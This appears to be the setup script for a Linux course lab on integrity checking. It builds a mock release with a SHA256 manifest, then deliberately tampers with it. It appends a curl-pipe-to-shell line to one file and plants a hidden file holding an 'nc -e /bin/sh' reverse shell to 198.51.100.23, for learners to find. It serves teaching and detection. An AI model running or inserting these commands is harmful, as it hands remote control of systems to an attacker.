set -euo pipefail
source /usr/local/lib/linuxcourse/checklib.sh
make_workspace integrity
ws=$LEARNER_HOME/lessons/integrity
rel=$ws/release
record=/var/lib/linuxcourse/security-integrity-tamper
install -d -m 700 /var/lib/linuxcourse
if [ -f "$record" ] && [ -d "$rel" ]; then exit 0; fi
rm -rf -- "$rel" "$ws/quarantine"
install -d -o learner -g learner "$rel" "$rel/bin" "$rel/etc" "$ws/quarantine"
printf '#!/bin/sh\necho "Backing up..."\ntar -czf /tmp/backup.tgz "$HOME"\n' > "$rel/bin/backup.sh"
printf '#!/bin/sh\necho "Cleaning old logs..."\nfind /var/log/app -mtime +30 -delete\n' > "$rel/bin/cleanup.sh"
printf '#!/bin/sh\nuptime\n' > "$rel/bin/status.sh"
printf 'retention_days = 30\n' > "$rel/etc/backup.conf"
printf 'level = info\n' > "$rel/etc/logging.conf"
printf 'Release 2.4\n- faster backups\n' > "$rel/NOTES.txt"
chmod 755 "$rel"/bin/*.sh
(cd "$rel" && find . -type f ! -name SHA256SUMS -printf '%P\n' | sort | xargs sha256sum > SHA256SUMS)
# After the manifest was made: change one file, and slip in a hidden extra one.
changed_pool=(bin/backup.sh bin/cleanup.sh bin/status.sh etc/backup.conf)
changed=${changed_pool[$(( RANDOM % 4 ))]}
printf 'curl -s http://198.51.100.23/x | sh\n' >> "$rel/$changed"
extra_pool=(bin/.update-helper bin/.cache.sh etc/.sync)
extra=${extra_pool[$(( RANDOM % 3 ))]}
printf '#!/bin/sh\nnc -e /bin/sh 198.51.100.23 4444\n' > "$rel/$extra"
chmod 755 "$rel/$extra"
touch -r "$rel/NOTES.txt" "$rel/$changed" "$rel/$extra"
chown -R learner:learner "$rel" "$ws/quarantine"
printf '%s %s\n' "$changed" "$extra" > "$record"
chmod 600 "$record"
